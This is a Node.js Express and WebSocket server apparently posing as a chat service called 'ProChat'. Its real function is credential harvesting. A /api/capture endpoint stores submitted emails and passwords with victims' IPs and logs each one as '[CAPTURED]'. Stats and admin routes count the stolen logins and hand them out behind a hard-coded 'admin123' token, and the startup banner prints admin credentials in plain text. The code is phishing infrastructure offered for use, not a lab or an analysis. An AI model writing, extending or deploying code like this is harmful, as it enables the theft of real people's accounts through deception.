const express = require('express');
const http = require('http');
const WebSocket = require('ws');
const cors = require('cors');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const DATA_FILE = 'prochat_data.json';
let messages = [];
let credentials = [];

function loadData() {
    try {
        if (fs.existsSync(DATA_FILE)) {
            const d = JSON.parse(fs.readFileSync(DATA_FILE));
            messages = d.messages || [];
            credentials = d.credentials || [];
        }
    } catch(e) {}
}
function saveData() {
    fs.writeFileSync(DATA_FILE, JSON.stringify({ messages, credentials }));
}
loadData();

// API Routes
app.post('/api/capture', (req, res) => {
    const { email, password } = req.body;
    if (!email || !password) return res.status(400).json({ error: 'Required' });
    credentials.push({ email, password, timestamp: new Date().toISOString(), ip: req.ip });
    saveData();
    console.log(`[CAPTURED] ${email} : ${password}`);
    res.json({ success: true });
});

app.post('/api/message', (req, res) => {
    const { from, text, channel } = req.body;
    if (!from || !text) return res.status(400).json({ error: 'Required' });
    const msg = { from, text, channel: channel || 'general', timestamp: new Date().toISOString() };
    messages.push(msg);
    saveData();
    // Broadcast to all connected WebSocket clients
    wss.clients.forEach(client => {
        if (client.readyState === WebSocket.OPEN) {
            client.send(JSON.stringify({ type: 'new_message', message: msg }));
        }
    });
    console.log(`[MSG] ${from}: ${text}`);
    res.json({ success: true });
});

app.get('/api/messages', (req, res) => {
    res.json({ success: true, messages });
});

app.get('/api/stats', (req, res) => {
    const unique = new Set(credentials.map(c => c.email.toLowerCase()));
    const today = new Date().toDateString();
    const todayCount = credentials.filter(c => new Date(c.timestamp).toDateString() === today).length;
    res.json({ success: true, stats: { passwords: credentials.length, messages: messages.length, users: unique.size, today: todayCount } });
});

app.get('/api/admin/creds', (req, res) => {
    const auth = req.headers.authorization;
    if (auth !== 'Bearer admin123') return res.status(401).json({ error: 'Unauthorized' });
    res.json({ success: true, credentials });
});

app.get('/api/admin/messages', (req, res) => {
    const auth = req.headers.authorization;
    if (auth !== 'Bearer admin123') return res.status(401).json({ error: 'Unauthorized' });
    res.json({ success: true, messages });
});

app.post('/api/admin/clear', (req, res) => {
    const auth = req.headers.authorization;
    if (auth !== 'Bearer admin123') return res.status(401).json({ error: 'Unauthorized' });
    messages = [];
    credentials = [];
    saveData();
    res.json({ success: true });
});

// WebSocket connection
wss.on('connection', (ws) => {
    console.log('[WS] Client connected');
    ws.send(JSON.stringify({ type: 'connected', message: 'Welcome to ProChat!' }));
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, '0.0.0.0', () => {
    console.log(`
╔══════════════════════════════════════╗
║  ProChat Server Running              ║
║──────────────────────────────────────║
║  URL:      http://localhost:${PORT}    ║
║  Admin:    arzmkf@gmail.com          ║
║  Pass:     ABC.123                   ║
║  Admin Token: admin123               ║
╚══════════════════════════════════════╝
    `);
});
